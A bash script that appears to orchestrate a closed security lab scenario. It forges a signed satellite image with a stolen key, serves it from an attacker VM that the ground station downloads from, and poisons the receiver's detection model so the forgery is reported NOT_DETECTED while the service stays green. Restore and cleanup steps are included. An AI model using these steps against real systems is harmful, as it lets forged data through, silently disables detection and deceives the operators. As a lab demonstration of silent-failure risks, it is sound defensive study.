#!/usr/bin/env bash
# S4 orchestration (run from the host, lab up). Silent failure: the detector is neutralised on
# the receiver (insider / poisoned update) and the service keeps running green.
#
#   & "C:\Program Files\Git\bin\bash.exe" run_s4.sh baseline   # forge -> SUSPECTED (detector works)
#   & "C:\Program Files\Git\bin\bash.exe" run_s4.sh poison     # blind the detector, restart service
#   & "C:\Program Files\Git\bin\bash.exe" run_s4.sh attack     # same forgery -> NOT_DETECTED (attacker wins)
#   & "C:\Program Files\Git\bin\bash.exe" run_s4.sh restore    # put the real detector back
#   & "C:\Program Files\Git\bin\bash.exe" run_s4.sh cleanup
set -uo pipefail
LAB="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
V="/c/Program Files/Vagrant/bin/vagrant"
IMG="nginx:1.27-alpine"
MODEL=/opt/eo-receiver/model/gdd_convnext_dinov3_v5.pt
STATE="$LAB/scenarios/s4_silent_failure/.last_id"
cd "$LAB" || exit 1
att () { timeout 120 "$V" ssh eo-attacker --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
gnd () { timeout 120 "$V" ssh eo-ground  --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
rcv () { timeout 120 "$V" ssh eo-receiver --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }

# Forge a tampered image (reuse S2 forge.py already on the attacker) and publish it; print its id.
forge_and_inject () {
  B=$(base64 -w0 scenarios/s2_stolen_key/forge.py)      # ensure the forge tool + key are present
  att "echo $B | base64 -d > /tmp/forge.py" >/dev/null
  ID=$(att "python3 /tmp/forge.py --key /tmp/stolen_key.pem --upstream http://192.168.56.10:8080 --out /tmp/forged_s4 | tail -1")
  [ -z "$ID" ] && { echo "forge failed (run S2 setup first)"; return 1; }
  echo "$ID" | tee -a "$STATE" >/dev/null
  att "pkill -f '^python3 -m http.server 8094' 2>/dev/null; setsid nohup python3 -m http.server 8094 --directory /tmp/forged_s4 </dev/null >/tmp/serve4.log 2>&1 & sleep 2" >/dev/null
  gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'cd /d/products && for e in png manifest.json manifest.sig; do wget -q -O $ID.\$e.part http://192.168.56.66:8094/$ID.\$e && mv $ID.\$e.part $ID.\$e; done'" >/dev/null
  att "pkill -f '^python3 -m http.server 8094' 2>/dev/null" >/dev/null
  echo "$ID"
}

verdict_of () {
  echo "waiting ~35s for the receiver to assess $1 ..."; sleep 35
  rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 300 | grep -F '$1' | tail -2"
}

case "${1:-}" in
  baseline)
    echo "=== S4 baseline: forge a tampered image, expect SUSPECTED (detector healthy)"
    ID=$(forge_and_inject) || exit 1; echo "forged $ID"
    verdict_of "$ID"; echo "(expect SUSPECTED: the detector still works)";;
  poison)
    echo "=== S4 poison: blinding the detector on the receiver (insider / poisoned update)"
    B=$(base64 -w0 scenarios/s4_silent_failure/poison_model.py)
    rcv "echo $B | base64 -d | sudo tee /opt/poison_model.py >/dev/null && sudo /opt/venv/bin/python /opt/poison_model.py --model $MODEL --mode weights && sudo systemctl restart eo-receiver && echo restarted"
    echo "(the service restarted normally -- nothing warns that the model was swapped)";;
  attack)
    echo "=== S4 attack: same kind of forgery against the POISONED detector"
    ID=$(forge_and_inject) || exit 1; echo "forged $ID"
    verdict_of "$ID"; echo "(expect NOT_DETECTED: silent failure -- the dashboard stays green)";;
  restore)
    rcv "sudo /opt/venv/bin/python /opt/poison_model.py --model $MODEL --restore && sudo systemctl restart eo-receiver && echo restored"
    ;;
  cleanup)
    for ID in $(cat "$STATE" 2>/dev/null); do
      gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'rm -f /d/products/$ID.*'"
    done
    rcv "sudo /opt/venv/bin/python /opt/poison_model.py --model $MODEL --restore 2>/dev/null; sudo rm -f /opt/poison_model.py ${MODEL}.orig /etc/eo-receiver/detector.json.orig; sudo systemctl restart eo-receiver; echo cleaned"
    att "rm -rf /tmp/forged_s4 2>/dev/null; echo att_cleaned"
    rm -f "$STATE";;
  *) echo "usage: bash run_s4.sh {baseline | poison | attack | restore | cleanup}";;
esac
